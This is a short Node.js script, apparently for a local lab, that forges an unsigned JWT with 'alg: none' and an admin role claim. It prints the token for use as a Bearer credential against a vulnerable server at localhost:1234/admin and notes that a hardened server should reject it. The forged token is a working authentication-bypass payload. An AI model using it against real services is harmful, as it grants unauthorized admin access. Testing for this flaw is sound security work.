// Create an unsigned JWT (alg: "none")

function base64url(input) {
  // input: string
  return Buffer.from(input, "utf8")
    .toString("base64")
    .replace(/\+/g, "-")
    .replace(/\//g, "_")
    .replace(/=+$/, "");
}

const header = { alg: "none", typ: "JWT" };
const payload = { sub: "attacker", role: "admin" };

const token = `${base64url(JSON.stringify(header))}.${base64url(
  JSON.stringify(payload)
)}.`;

console.log("\n=== Unsigned token (alg:none) ===\n");
console.log(token);
console.log(
  "\nUse this token in Authorization: Bearer <token> to test the vulnerable server (http://localhost:1234/admin)\nNote: hardened server should reject this.\n"
);